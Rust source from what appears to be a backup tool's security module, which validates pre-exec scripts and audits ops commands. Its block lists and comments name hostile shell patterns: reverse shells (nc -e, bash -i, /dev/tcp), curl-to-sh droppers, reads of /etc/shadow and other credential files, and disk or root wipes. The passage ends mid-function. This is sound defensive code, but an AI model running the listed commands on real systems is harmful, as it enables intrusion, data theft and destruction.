use crate::config::{PreExecConfig, PreExecMode, RemoteOs, SecurityConfig};
use crate::error::{MavltBackupError, Result};
use crate::security::windows_exec_guard;
use sha2::{Digest, Sha256};

const MAX_INLINE_SCRIPT_BYTES: usize = 16 * 1024;
const MAX_SCRIPT_PATH_LEN: usize = 256;
const MAX_ARG_LEN: usize = 128;
const MAX_ARGS_COUNT: usize = 16;

/// Validates a job's Pre-Exec configuration against global security policy and static safety guards.
pub fn validate_pre_exec(pre: &PreExecConfig, sec: &SecurityConfig) -> Result<()> {
    validate_pre_exec_for_job(pre, None, sec)
}

/// OS-aware wrapper for validating a job's Pre-Exec configuration.
pub fn validate_pre_exec_for_job_os(
    os: RemoteOs,
    pre: &PreExecConfig,
    fallback_base_path: Option<&str>,
    sec: &SecurityConfig,
) -> Result<()> {
    match os {
        RemoteOs::Linux => validate_pre_exec_for_job(pre, fallback_base_path, sec),
        RemoteOs::Windows => {
            windows_exec_guard::validate_windows_pre_exec(pre, fallback_base_path, sec)
        }
    }
}

/// OS-aware default script pattern for `per_subdir_script` (`backup.sh` on Linux, `backup.ps1` on Windows).
pub fn resolved_subdir_script_name_for_os(os: RemoteOs, pre: &PreExecConfig) -> &str {
    match os {
        RemoteOs::Linux => resolved_subdir_script_name(pre),
        RemoteOs::Windows => windows_exec_guard::resolved_windows_subdir_script_name(pre),
    }
}

/// OS-aware dangerous script audit.
pub fn audit_dangerous_script_for_os(
    os: RemoteOs,
    script: &str,
    block_rm_wildcard_or_relative: bool,
) -> Result<()> {
    match os {
        RemoteOs::Linux => {
            audit_dangerous_script_with_options(script, block_rm_wildcard_or_relative)
        }
        RemoteOs::Windows => windows_exec_guard::audit_dangerous_windows_script_with_options(
            script,
            block_rm_wildcard_or_relative,
        ),
    }
}

/// OS-aware interactive Ops command audit.
pub fn audit_dangerous_ops_command_for_os(
    os: RemoteOs,
    cmd_line: &str,
    block_rm_wildcard_or_relative: bool,
) -> Result<()> {
    match os {
        RemoteOs::Linux => {
            audit_dangerous_ops_command_with_options(cmd_line, block_rm_wildcard_or_relative)
        }
        RemoteOs::Windows => windows_exec_guard::audit_dangerous_windows_ops_command_with_options(
            cmd_line,
            block_rm_wildcard_or_relative,
        ),
    }
}

/// OS-aware safe invocation builder for job `pre_exec`.
pub fn build_safe_exec_invocation_for_os(
    os: RemoteOs,
    pre: &PreExecConfig,
    sec: &SecurityConfig,
) -> Result<(String, Option<Vec<u8>>)> {
    match os {
        RemoteOs::Linux => build_safe_exec_invocation(pre, sec),
        RemoteOs::Windows => windows_exec_guard::build_safe_windows_exec_invocation(pre, sec),
    }
}

/// OS-aware safe invocation builder for a discovered multi-tenant script.
pub fn build_safe_subdir_exec_invocation_for_os(
    os: RemoteOs,
    subdir_path: &str,
    script_path: &str,
    args: &[String],
    run_in_script_dir: bool,
    sec: &SecurityConfig,
) -> Result<(String, Option<Vec<u8>>)> {
    match os {
        RemoteOs::Linux => build_safe_subdir_exec_invocation(
            subdir_path,
            script_path,
            args,
            run_in_script_dir,
            sec,
        )
        .map(|cmd| (cmd, None)),
        RemoteOs::Windows => windows_exec_guard::build_safe_windows_subdir_exec_invocation(
            subdir_path,
            script_path,
            args,
            run_in_script_dir,
            sec,
        ),
    }
}

/// Validates a job's Pre-Exec configuration with optional `source.remote_path` fallback for `per_subdir_script`.
pub fn validate_pre_exec_for_job(
    pre: &PreExecConfig,
    fallback_base_path: Option<&str>,
    sec: &SecurityConfig,
) -> Result<()> {
    if !pre.enabled {
        return Ok(());
    }

    if !sec.allow_remote_exec {
        return Err(MavltBackupError::Security(
            "remote pre_exec is globally disabled by security.allow_remote_exec = false".into(),
        ));
    }

    if pre.timeout_secs < 5 || pre.timeout_secs > 3600 {
        return Err(MavltBackupError::Validation(
            "pre_exec.timeout_secs must be between 5 and 3600 seconds".into(),
        ));
    }
    if pre.wait_after_secs > 60 {
        return Err(MavltBackupError::Validation(
            "pre_exec.wait_after_secs must be <= 60 seconds".into(),
        ));
    }

    match pre.mode {
        PreExecMode::ScriptPath => {
            let path = pre.script_path.as_deref().map(str::trim).unwrap_or("");
            validate_script_path(path, &sec.allowed_script_prefixes)?;
            if pre.args.len() > MAX_ARGS_COUNT {
                return Err(MavltBackupError::Validation(format!(
                    "pre_exec.args cannot exceed {MAX_ARGS_COUNT} arguments"
                )));
            }
            for arg in &pre.args {
                validate_script_arg(arg)?;
            }
        }
        PreExecMode::PerSubdirScript => {
            let base = resolved_subdir_base(pre, fallback_base_path);
            validate_script_path(base, &sec.allowed_script_prefixes)?;
            let script_name = resolved_subdir_script_name(pre);
            validate_script_name_pattern(script_name)?;
            if pre.args.len() > MAX_ARGS_COUNT {
                return Err(MavltBackupError::Validation(format!(
                    "pre_exec.args cannot exceed {MAX_ARGS_COUNT} arguments"
                )));
            }
            for arg in &pre.args {
                validate_script_arg(arg)?;
            }
            for dir in pre.include_subdirs.iter().chain(pre.exclude_subdirs.iter()) {
                validate_subdir_name(dir)?;
            }
        }
        PreExecMode::InlineScript => {
            if !sec.allow_inline_scripts {
                return Err(MavltBackupError::Security(
                    "inline dynamic scripts are disabled by security.allow_inline_scripts = false (use script_path allowlist mode)".into(),
                ));
            }
            let script = pre.inline_script.as_deref().unwrap_or("");
            if script.trim().is_empty() {
                return Err(MavltBackupError::Validation(
                    "pre_exec.inline_script cannot be empty when mode = inline_script".into(),
                ));
            }
            if script.len() > MAX_INLINE_SCRIPT_BYTES {
                return Err(MavltBackupError::Validation(format!(
                    "pre_exec.inline_script exceeds max size ({MAX_INLINE_SCRIPT_BYTES} bytes)"
                )));
            }
            if script.bytes().any(|b| b == 0) {
                return Err(MavltBackupError::Security(
                    "pre_exec.inline_script cannot contain NUL bytes".into(),
                ));
            }
            audit_dangerous_script_with_options(script, sec.block_rm_wildcard_or_relative)?;
        }
    }

    Ok(())
}

pub fn resolved_subdir_base<'a>(
    pre: &'a PreExecConfig,
    fallback_base_path: Option<&'a str>,
) -> &'a str {
    pre.subdir_base_path
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .or_else(|| fallback_base_path.map(str::trim).filter(|s| !s.is_empty()))
        .unwrap_or("")
}

pub fn resolved_subdir_script_name(pre: &PreExecConfig) -> &str {
    pre.script_name
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .unwrap_or("backup.sh")
}

pub fn validate_script_path(path: &str, allowed_prefixes: &[String]) -> Result<()> {
    if path.is_empty() || path.len() > MAX_SCRIPT_PATH_LEN {
        return Err(MavltBackupError::Validation(
            "pre_exec.script_path must be a non-empty absolute path (<= 256 chars)".into(),
        ));
    }
    if !path.starts_with('/') {
        return Err(MavltBackupError::Security(
            "pre_exec.script_path must be an absolute path starting with '/'".into(),
        ));
    }
    if path.split('/').any(|seg| seg == "..") {
        return Err(MavltBackupError::Security(
            "pre_exec.script_path cannot contain '..' traversal segments".into(),
        ));
    }
    // Strict allowlist: zero spaces, quotes, semicolons, pipes, backticks, $, redirections
    if !path
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-'))
    {
        return Err(MavltBackupError::Security(
            "pre_exec.script_path contains forbidden characters (only [a-zA-Z0-9/._-] allowed to prevent shell injection)".into(),
        ));
    }

    if !allowed_prefixes.is_empty() {
        let allowed = allowed_prefixes.iter().any(|pref| {
            let p = pref.trim();
            if p.is_empty() {
                return false;
            }
            if p.ends_with('/') {
                path.starts_with(p)
            } else {
                path == p || (path.starts_with(p) && path.as_bytes().get(p.len()) == Some(&b'/'))
            }
        });
        if !allowed {
            return Err(MavltBackupError::Security(format!(
                "pre_exec.script_path '{path}' is outside security.allowed_script_prefixes"
            )));
        }
    }
    Ok(())
}

fn validate_script_name_pattern(name: &str) -> Result<()> {
    if name.is_empty() || name.len() > 128 {
        return Err(MavltBackupError::Validation(
            "pre_exec.script_name must be 1..=128 chars (e.g. backup.sh or *.sh)".into(),
        ));
    }
    if name.contains('/') || name.contains("..") {
        return Err(MavltBackupError::Security(
            "pre_exec.script_name cannot contain '/' or '..'".into(),
        ));
    }
    if !name
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '*'))
    {
        return Err(MavltBackupError::Security(format!(
            "pre_exec.script_name '{name}' contains forbidden characters (only [a-zA-Z0-9._*-] allowed)"
        )));
    }
    Ok(())
}

fn validate_subdir_name(name: &str) -> Result<()> {
    let trimmed = name.trim();
    if trimmed.is_empty() || trimmed.len() > 128 {
        return Err(MavltBackupError::Validation(
            "pre_exec subdir filter entries must be 1..=128 chars".into(),
        ));
    }
    if trimmed.contains('/') || trimmed == "." || trimmed == ".." {
        return Err(MavltBackupError::Security(format!(
            "invalid pre_exec subdir name '{trimmed}'"
        )));
    }
    if !trimmed
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
    {
        return Err(MavltBackupError::Security(format!(
            "pre_exec subdir name '{trimmed}' contains forbidden characters"
        )));
    }
    Ok(())
}

fn validate_script_arg(arg: &str) -> Result<()> {
    if arg.is_empty() || arg.len() > MAX_ARG_LEN {
        return Err(MavltBackupError::Validation(
            "each pre_exec.args entry must be 1..=128 chars".into(),
        ));
    }
    if !arg
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '/' | '.' | '_' | '-' | ':' | '=' | ','))
    {
        return Err(MavltBackupError::Security(format!(
            "pre_exec argument '{arg}' contains forbidden shell metacharacters"
        )));
    }
    Ok(())
}

/// Joins trailing backslash line-continuations so obfuscated multi-line commands
/// (e.g. `rm \\\n -rf /`) are audited as a single logical shell line.
fn join_shell_continuations(script: &str) -> Vec<String> {
    let mut lines = Vec::new();
    let mut acc = String::new();
    for raw in script.lines() {
        let trimmed = raw.trim();
        if acc.is_empty() && (trimmed.is_empty() || trimmed.starts_with('#')) {
            continue;
        }
        if let Some(prefix) = trimmed.strip_suffix('\\') {
            acc.push_str(prefix);
            acc.push(' ');
        } else {
            acc.push_str(trimmed);
            let compact: String = acc
                .split_whitespace()
                .collect::<Vec<_>>()
                .join(" ")
                .to_ascii_lowercase();
            if !compact.is_empty() {
                lines.push(compact);
            }
            acc.clear();
        }
    }
    if !acc.trim().is_empty() {
        let compact: String = acc
            .split_whitespace()
            .collect::<Vec<_>>()
            .join(" ")
            .to_ascii_lowercase();
        if !compact.is_empty() {
            lines.push(compact);
        }
    }
    lines
}

pub const RM_WILDCARD_BLOCK_MSG: &str =
    "安全策略已拦截高危命令：禁止使用通配符或相对路径执行批量删除 (`rm *` / `rm -rf .`)";

pub fn is_rm_wildcard_block_err(err: &MavltBackupError) -> bool {
    matches!(err, MavltBackupError::Security(msg) if msg.contains("禁止使用通配符或相对路径执行批量删除"))
}

/// Static security audit blocking destructive wipes, batch deletion, reverse shells,
/// droppers, disk formatters, firewall/SSH suicide, and privilege tampering.
pub fn audit_dangerous_script(script: &str) -> Result<()> {
    audit_dangerous_script_with_options(script, true)
}

/// Static security audit with configurable `block_rm_wildcard_or_relative` guard.
/// Critical root/system wipes (`rm -rf /`, `/etc`, `~`, etc.) remain permanently blocked.
pub fn audit_dangerous_script_with_options(
    script: &str,
    block_rm_wildcard_or_relative: bool,
) -> Result<()> {
    let normalized_lines = join_shell_continuations(script);

    let joined = normalized_lines.join("\n");

    const BLOCKED_SUBSTRINGS: &[(&str, &str)] = &[
        (
            "--no-preserve-root",
            "禁止使用 `--no-preserve-root` 破坏根目录",
        ),
        ("mkfs.", "禁止执行磁盘格式化命令 (`mkfs`)"),
        ("wipefs", "禁止擦除磁盘文件系统签名 (`wipefs`)"),
        ("blkdiscard", "禁止擦除块设备 (`blkdiscard`)"),
        ("hdparm --security-erase", "禁止磁盘安全擦除 (`hdparm`)"),
        ("dd if=", "禁止执行底层块读写命令 (`dd if=`)"),
        ("dd of=/dev/", "禁止直接覆写块设备 (`dd of=/dev/`)"),
        ("> /dev/sd", "禁止直接覆写磁盘设备 (`/dev/sd*`)"),
        (">/dev/sd", "禁止直接覆写磁盘设备 (`/dev/sd*`)"),
        ("> /dev/nvme", "禁止直接覆写磁盘设备 (`/dev/nvme*`)"),
        (">/dev/nvme", "禁止直接覆写磁盘设备 (`/dev/nvme*`)"),
        ("> /dev/vd", "禁止直接覆写磁盘设备 (`/dev/vd*`)"),
        (">/dev/vd", "禁止直接覆写磁盘设备 (`/dev/vd*`)"),
        (":(){", "禁止执行 Fork 炸弹"),
        ("bash -i >&", "禁止交互式反弹 Shell (`bash -i >&`)"),
        ("sh -i >&", "禁止交互式反弹 Shell (`sh -i >&`)"),
        ("nc -e", "禁止 Netcat 远程 Shell (`nc -e`)"),
        ("ncat -e", "禁止 Ncat 远程 Shell (`ncat -e`)"),
        ("socat exec", "禁止 Socat 远程 Shell (`socat exec`)"),
        (
            "authorized_keys",
            "禁止篡改 SSH 授权公钥 (`authorized_keys`)",
        ),
        ("/etc/shadow", "禁止访问系统密码哈希文件 (`/etc/shadow`)"),
        ("/etc/gshadow", "禁止访问系统组密码文件 (`/etc/gshadow`)"),
        ("/etc/passwd", "禁止篡改系统账号文件 (`/etc/passwd`)"),
        ("/etc/sudoers", "禁止篡改 sudo 提权配置 (`/etc/sudoers`)"),
        ("visudo", "禁止篡改 sudo 配置 (`visudo`)"),
        ("iptables -f", "禁止清空防火墙规则 (`iptables -F`)"),
        (
            "iptables --flush",
            "禁止清空防火墙规则 (`iptables --flush`)",
        ),
        ("iptables -x", "禁止删除防火墙链 (`iptables -X`)"),
        ("nft flush ruleset", "禁止清空 nftables 规则集"),
        ("ufw disable", "禁止关闭 UFW 防火墙 (`ufw disable`)"),
        ("ufw reset", "禁止重置 UFW 防火墙 (`ufw reset`)"),
        (
            "systemctl stop firewalld",
            "禁止停止系统防火墙 (`firewalld`)",
        ),
        ("systemctl stop sshd", "禁止停止 SSH 服务导致失联 (`sshd`)"),
        ("systemctl stop ssh ", "禁止停止 SSH 服务导致失联 (`ssh`)"),
        ("systemctl disable sshd", "禁止禁用 SSH 服务 (`sshd`)"),
        ("service sshd stop", "禁止停止 SSH 服务 (`sshd`)"),
        ("service ssh stop", "禁止停止 SSH 服务 (`ssh`)"),
        (
            "docker system prune",
            "禁止批量清空 Docker 全部镜像/容器/卷 (`docker system prune`)",
        ),
        (
            "docker volume prune",
            "禁止批量清空 Docker 数据卷 (`docker volume prune`)",
        ),
        (
            "docker container prune",
            "禁止批量清除 Docker 容器 (`docker container prune`)",
        ),
        (
            "shutil.rmtree",
            "禁止通过 Python 一行脚本批量递归删除 (`shutil.rmtree`)",
        ),
        (
            "fileutils.rm_rf",
            "禁止通过 Ruby 批量递归删除 (`FileUtils.rm_rf`)",
        ),
        ("fs.rmsync", "禁止通过 Node.js 批量删除 (`fs.rmSync`)"),
        ("rimraf", "禁止执行批量删除工具 (`rimraf`)"),
        ("drop database", "禁止直接删除数据库 (`DROP DATABASE`)"),
        ("drop schema", "禁止直接删除数据库 Schema (`DROP SCHEMA`)"),
        ("truncate table", "禁止直接清空数据表 (`TRUNCATE TABLE`)"),
        ("flushall", "禁止清空全部 Redis 数据 (`FLUSHALL`)"),
        ("flushdb", "禁止清空 Redis 当前库 (`FLUSHDB`)"),
    ];

    for (needle, reason) in BLOCKED_SUBSTRINGS {
        if joined.contains(needle) {
            return Err(MavltBackupError::Security(format!(
                "安全策略已拦截高危命令：{reason}"
            )));
        }
    }

    // Restrict /dev/tcp/ and /dev/udp/ strictly to safe standalone port-connectivity probes.
    // Blocks interactive reverse shells (e.g., `bash -i > /dev/tcp/...`), fd redirection chains,
    // and data exfiltration (e.g., `cat ... > /dev/tcp/...` or `echo $SECRET > /dev/tcp/...`).
    for line in &normalized_lines {
        if (line.contains("/dev/tcp/") || line.contains("/dev/udp/"))
            && !is_safe_dev_net_probe(line)
        {
            return Err(MavltBackupError::Security(
                "安全策略已拦截高危命令：禁止利用 `/dev/tcp/` 或 `/dev/udp/` 建立反弹 Shell 或外传数据（仅允许独立的空负载端口连通性探测）"
                    .into(),
            ));
        }
    }

    // Token- and boundary-aware command checks across all shell segments (including $(...) and `...`).
    for line in &normalized_lines {
        for segment in split_shell_segments(line) {
            let tokens: Vec<&str> = segment.split_whitespace().collect();
            if tokens.is_empty() {
                continue;
            }
            let Some((cmd, args)) = extract_effective_command(&tokens) else {
                continue;
            };

            if matches!(cmd, "reboot" | "poweroff" | "shutdown" | "halt") {
                return Err(MavltBackupError::Security(format!(
                    "安全策略已拦截高危命令：禁止关机或重启主机 (`{cmd}`)"
                )));
            }
            if matches!(cmd, "init" | "telinit") && matches!(args.first().copied(), Some("0" | "6"))
            {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截高危命令：禁止关机或重启主机 (`init 0/6`)".into(),
                ));
            }
            if cmd == "systemctl"
                && args
                    .iter()
                    .any(|a| matches!(*a, "poweroff" | "reboot" | "halt" | "emergency" | "rescue"))
            {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截高危命令：禁止通过 systemctl 关机/重启或进入救援模式".into(),
                ));
            }
            if matches!(
                cmd,
                "useradd" | "usermod" | "userdel" | "passwd" | "chpasswd"
            ) {
                return Err(MavltBackupError::Security(format!(
                    "安全策略已拦截高危命令：禁止修改系统账号与口令 (`{cmd}`)"
                )));
            }
            if matches!(
                cmd,
                "fdisk" | "parted" | "sfdisk" | "mkfs" | "mke2fs" | "mkswap"
            ) {
                return Err(MavltBackupError::Security(format!(
                    "安全策略已拦截高危命令：禁止磁盘分区或格式化 (`{cmd}`)"
                )));
            }
            if matches!(cmd, "shred" | "srm" | "wipe") {
                return Err(MavltBackupError::Security(format!(
                    "安全策略已拦截高危命令：禁止粉碎或擦除文件 (`{cmd}`)"
                )));
            }
            if cmd == "eval" {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截高危命令：禁止使用 `eval` 动态绕过执行".into(),
                ));
            }
            if matches!(cmd, "killall" | "pkill")
                && args.iter().any(|a| *a == "-9" || *a == "-kill")
            {
                return Err(MavltBackupError::Security(format!(
                    "安全策略已拦截高危命令：禁止批量强杀进程 (`{cmd} -9`)"
                )));
            }
            if cmd == "kill"
                && args.iter().any(|a| *a == "-1" || *a == "1")
                && args
                    .iter()
                    .any(|a| *a == "-9" || *a == "-kill" || *a == "-sigkill")
            {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截高危命令：禁止强杀全部进程或 init 进程 (`kill -9 -1/1`)".into(),
                ));
            }
            if cmd == "find" {
                let has_delete = args.contains(&"-delete");
                let has_exec_rm = args.windows(2).any(|w| {
                    matches!(w[0], "-exec" | "-execdir" | "-ok" | "-okdir")
                        && matches!(
                            normalize_cmd_name(w[1]),
                            "rm" | "unlink" | "shred" | "rmdir" | "truncate"
                        )
                });
                if has_delete || has_exec_rm {
                    return Err(MavltBackupError::Security(
                        "安全策略已拦截高危命令：禁止通过 `find -delete / -exec rm` 批量删除文件"
                            .into(),
                    ));
                }
            }
            if cmd == "xargs" {
                let runs_destructive = args.iter().any(|a| {
                    matches!(
                        normalize_cmd_name(a),
                        "rm" | "unlink" | "shred" | "rmdir" | "truncate"
                    )
                });
                if runs_destructive {
                    return Err(MavltBackupError::Security(
                        "安全策略已拦截高危命令：禁止通过 `xargs rm/unlink/shred` 批量删除文件"
                            .into(),
                    ));
                }
            }
            if cmd == "rsync"
                && args.iter().any(|a| {
                    *a == "--delete" || a.starts_with("--delete-") || *a == "--remove-source-files"
                })
            {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截高危命令：禁止执行带 `--delete` 的 `rsync` 覆盖清空".into(),
                ));
            }
            if cmd == "git"
                && (args
                    .windows(2)
                    .any(|w| w[0] == "clean" && w[1].starts_with('-') && w[1].contains('f'))
                    || args.windows(2).any(|w| w[0] == "reset" && w[1] == "--hard"))
            {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截高危命令：禁止执行 `git clean -f / git reset --hard` 批量清除工作区".into(),
                ));
            }
            if cmd == "docker"
                && args
                    .first()
                    .copied()
                    .map(|a| matches!(a, "rm" | "rmi"))
                    .unwrap_or(false)
                && (args
                    .iter()
                    .any(|a| a.contains('$') || *a == "-f" || *a == "--force")
                    && args.len() >= 3)
            {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截高危命令：禁止批量强制删除 Docker 容器或镜像".into(),
                ));
            }
            if cmd == "kubectl" && args.first().copied() == Some("delete") {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截高危命令：禁止通过命令面板执行 `kubectl delete`".into(),
                ));
            }
            if cmd == "chmod"
                && args
                    .iter()
                    .any(|a| matches!(*a, "777" | "0777" | "000" | "0000" | "a-rwx"))
                && args.iter().any(|a| is_critical_root_target(a))
            {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截高危命令：禁止修改关键系统目录权限 (`chmod 777/000 /`)".into(),
                ));
            }
            if cmd == "chown"
                && args.iter().any(|a| *a == "-r" || *a == "--recursive")
                && args.iter().any(|a| is_critical_root_target(a))
            {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截高危命令：禁止递归篡改关键系统目录属主 (`chown -R`)".into(),
                ));
            }
            if cmd == "mv" && args.iter().any(|a| is_critical_root_target(a)) {
                return Err(MavltBackupError::Security(
                    "安全策略已拦截高危命令：禁止移动关键系统目录 (`mv`)".into(),
                ));
            }
            if cmd == "rm" {
                let mut recursive = false;
                let mut force = false;
                let mut targets = Vec::new();
                for a in args {
                    if a.starts_with("--") {
                        if *a == "--recursive" {
                            recursive = true;
                        } else if *a == "--force" {
                            force = true;
                        }
                    } else if a.starts_with('-') && a.len() > 1 {
                        if a.contains('r') {
                            recursive = true;
                        }
                        if a.contains('f') {
                            force = true;
                        }
                    } else {
                        targets.push(*a);
                    }
                }
                // Critical root/system directory wipes are ALWAYS blocked regardless of settings.
                if (recursive || force) && targets.iter().any(|t| is_critical_root_target(t)) {
                    return Err(MavltBackupError::Security(
                        "安全策略已拦截高危命令：禁止递归删除根目录或关键系统目录 (`rm -rf /`)"
                            .into(),
                    ));
                }
                if block_rm_wildcard_or_relative
                    && targets.iter().any(|t| is_wildcard_or_mass_delete_target(t))
                {
                    return Err(MavltBackupError::Security(RM_WILDCARD_BLOCK_MSG.into()));
                }
                // Allow a single narrow staging dir cleanup strictly inside `/tmp/<subdir>` in backup scripts,
                // but block multi-target `rm -rf a b` batch wipes when the wildcard/mass-delete guard is active.
                if block_rm_wildcard_or_relative && (recursive || force) && targets.len() > 1 {
                    return Err(MavltBackupError::Security(
                        "安全策略已拦截高危命令：禁止单条 `rm` 命令同时批量删除多个目标".into(),
                    ));
                }
            }
        }
    }

    // Block download-and-execute dropper pipes (curl/wget/base64 piped into sh/bash/python/perl/ruby/php)
    for line in &normalized_lines {
        let has_dl = line.contains("curl ") || line.contains("wget ");
        let pipes_to_shell = line.contains("| sh")
            || line.contains("| bash")
            || line.contains("|sh")
            || line.contains("|bash")
            || line.contains("| python")
            || line.contains("| perl")
            || line.contains("| ruby")
            || line.contains("| php");
        if has_dl && pipes_to_shell {
            return Err(MavltBackupError::Security(
                "安全策略已拦截高危远端下载执行管道（curl/wget | sh）".into(),
            ));
        }
        if line.contains("base64 -d") && pipes_to_shell {
            return Err(MavltBackupError::Security(
                "安全策略已拦截高危编码执行管道（base64 -d | sh）".into(),
            ));
        }
    }

    Ok(())
}

/// Stricter interactive guard for Server Ops custom diagnostic commands:
/// blocks ALL destructive file deletion/truncation/clobbering commands and nested inline
/// interpreter subshells in addition to `audit_dangerous_script`.
pub fn audit_dangerous_ops_command(cmd_line: &str) -> Result<()> {
    audit_dangerous_ops_command_with_options(cmd_line, true)
}

/// Interactive ops command audit with optional `allow_rm_wildcard` override (when `block_rm_wildcard_or_relative`
/// is disabled or explicitly confirmed via admin password). Critical root wipes, redirects, and nested shells
/// remain permanently blocked.
pub fn audit_dangerous_ops_command_with_options(
    cmd_line: &str,
    block_rm_wildcard_or_relative: bool,
) -> Result<()> {
    audit_dangerous_script_with_options(cmd_line, block_rm_wildcard_or_relative)?;

    for compact in join_shell_continuations(cmd_line) {
        // Block shell truncation redirects against any file path (`:> ...`, `> ...`, `>> ...`)
        // while still allowing harmless stderr/null redirects like `2>/dev/null` or `2>&1`.
        if has_dangerous_file_clobber_redirect(&compact) {
            return Err(MavltBackupError::Security(
                "安全策略已拦截：运维命令框禁止使用重定向覆写或清空服务器文件（修改配置请使用「配置文件」安全编辑器）".into(),
            ));
        }

        for segment in split_shell_segments(&compact) {
            let tokens: Vec<&str> = segment.split_whitespace().collect();
            if tokens.is_empty() {
                continue;
            }
            let Some((cmd, args)) = extract_effective_command(&tokens) else {
                continue;
            };
            if matches!(
                cmd,
                "rm" | "rmdir" | "unlink" | "shred" | "srm" | "wipe" | "truncate" | "dd"
            ) {
                // When admin explicitly disabled/overrode the wildcard/relative `rm` guard,
                // permit ONLY when every non-flag target is a non-critical wildcard/relative target
                // (prevents piggybacking explicit critical files like `rm /etc/hosts *`).
                let path_targets: Vec<&str> = args
                    .iter()
                    .copied()
                    .filter(|a| !a.starts_with('-'))
                    .collect();
                let allowed_rm_override = !block_rm_wildcard_or_relative
                    && cmd == "rm"
                    && !path_targets.is_empty()
                    && path_targets
                        .iter()
                        .all(|t| is_wildcard_or_mass_delete_target(t));
                if !allowed_rm_override {
                    return Err(MavltBackupError::Security(format!(
                        "安全策略已拦截：运维命令框禁止执行删除/清空类命令 (`{cmd}`)。如需删除单个文件请前往「文件管理」开启删除锁并经二次验证后操作"
                    )));
                }
            }
            // Block nested inline-exec shells/interpreters that can evade static command auditing.
            let is_shell_inline = matches!(cmd, "sh" | "bash" | "dash" | "zsh" | "ksh" | "ash")
                && args.iter().any(|a| {
                    *a == "-c" || (a.starts_with('-') && a.contains('c') && !a.starts_with("--"))
                });
            let is_interp_inline = (cmd.starts_with("python") && args.contains(&"-c"))
                || (matches!(cmd, "perl" | "ruby" | "node" | "php")
                    && args.iter().any(|a| matches!(*a, "-e" | "-r")));
            if is_shell_inline || is_interp_inline {
                return Err(MavltBackupError::Security(format!(
                    "安全策略已拦截：运维命令框禁止嵌套内联解释器执行 (`{cmd}`)"
                )));
            }
        }
    }
    Ok(())
}

fn normalize_cmd_name(raw: &str) -> &str {
    let trimmed = raw.trim_matches(['"', '\'', '\\']);
    trimmed.rsplit('/').next().unwrap_or(trimmed)
}

fn extract_effective_command<'a>(tokens: &'a [&'a str]) -> Option<(&'a str, &'a [&'a str])> {
    let mut i = 0;
    while i < tokens.len() {
        let base = normalize_cmd_name(tokens[i]);
        match base {
            // Unwrap shell compound / control tokens so `{ rm -rf /; }` or `if true; then rm ...` cannot hide commands
            "{" | "}" | "!" | "if" | "then" | "elif" | "else" | "do" | "while" | "until" => {
                i += 1;
            }
            "sudo" | "doas" | "exec" | "command" | "nohup" | "nice" | "ionice" | "env"
            | "busybox" | "time" => {
                i += 1;
                while i < tokens.len() && (tokens[i].starts_with('-') || tokens[i].contains('=')) {
                    i += 1;
                }
            }
            "timeout" => {
                i += 1;
                while i < tokens.len() && tokens[i].starts_with('-') {
                    i += 1;
                }
                // skip duration arg
                if i < tokens.len() {
                    i += 1;
                }
            }
            _ => {
                // skip leading VAR=val assignments
                if tokens[i].contains('=') && !tokens[i].starts_with('-') {
                    i += 1;
                    continue;
                }
                return Some((base, &tokens[i + 1..]));
            }
        }
    }
    None
}

fn has_dangerous_file_clobber_redirect(compact_line: &str) -> bool {
    let bytes = compact_line.as_bytes();
    let mut idx = 0;
    let mut in_single = false;
    let mut in_double = false;
    while idx < bytes.len() {
        let b = bytes[idx];
        if b == b'\'' && !in_double {
            in_single = !in_single;
            idx += 1;
            continue;
        }
        if b == b'"' && !in_single {
            in_double = !in_double;
            idx += 1;
            continue;
        }
        if !in_single && !in_double && b == b'>' {
            let mut j = idx + 1;
            if j < bytes.len() && bytes[j] == b'>' {
                j += 1;
            }
            if j < bytes.len() && bytes[j] == b'&' {
                idx = j + 1;
                continue;
            }
            while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                j += 1;
            }
            let rest = &compact_line[j..];
            let target = rest
                .split_whitespace()
                .next()
                .unwrap_or("")
                .trim_matches(['"', '\'', ';', ')']);
            // Block unquoted shell file redirections in interactive ops diagnostics,
            // permitting /dev/null, /dev/stderr, /dev/stdout, and bash /dev/tcp/ or /dev/udp/ probes.
            if !target.is_empty()
                && !matches!(target, "/dev/null" | "/dev/stderr" | "/dev/stdout")
                && !target.starts_with("/dev/tcp/")
                && !target.starts_with("/dev/udp/")
            {
                return true;
            }
        }
        idx += 1;
    }
    false
}

fn is_valid_dev_net_target(target: &str) -> bool {
    let rest = target
        .strip_prefix("/dev/tcp/")
        .or_else(|| target.strip_prefix("/dev/udp/"));
    let Some(rest) = rest else {
        return false;
    };
    let Some((host, port)) = rest.split_once('/') else {
        return false;
    };
    !host.is_empty()
        && host
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b':' | b'[' | b']'))
        && !port.is_empty()
        && port.len() <= 5
        && port.bytes().all(|b| b.is_ascii_digit())
}

/// Allows ONLY standalone zero-payload port probes using `/dev/tcp/<host>/<port>` or `/dev/udp/<host>/<port>`:
/// - `[timeout <secs>] exec <3..9><>/dev/{tcp,udp}/<host>/<port> [2>/dev/null|2>&1]`
/// - `[timeout <secs>] (echo|:|true) > /dev/{tcp,udp}/<host>/<port> [2>/dev/null|2>&1]`
fn is_safe_dev_net_probe(line: &str) -> bool {
    let cleaned = line.replace("2>&1", " ").replace("2>/dev/null", " ");
    if cleaned.contains('|')
        || cleaned.contains(';')
        || cleaned.contains('`')
        || cleaned.contains('&')
        || cleaned.contains('$')
        || (cleaned.contains('<') && !cleaned.contains("<>"))
    {
        return false;
    }
    let mut tokens: Vec<&str> = cleaned.split_whitespace().collect();
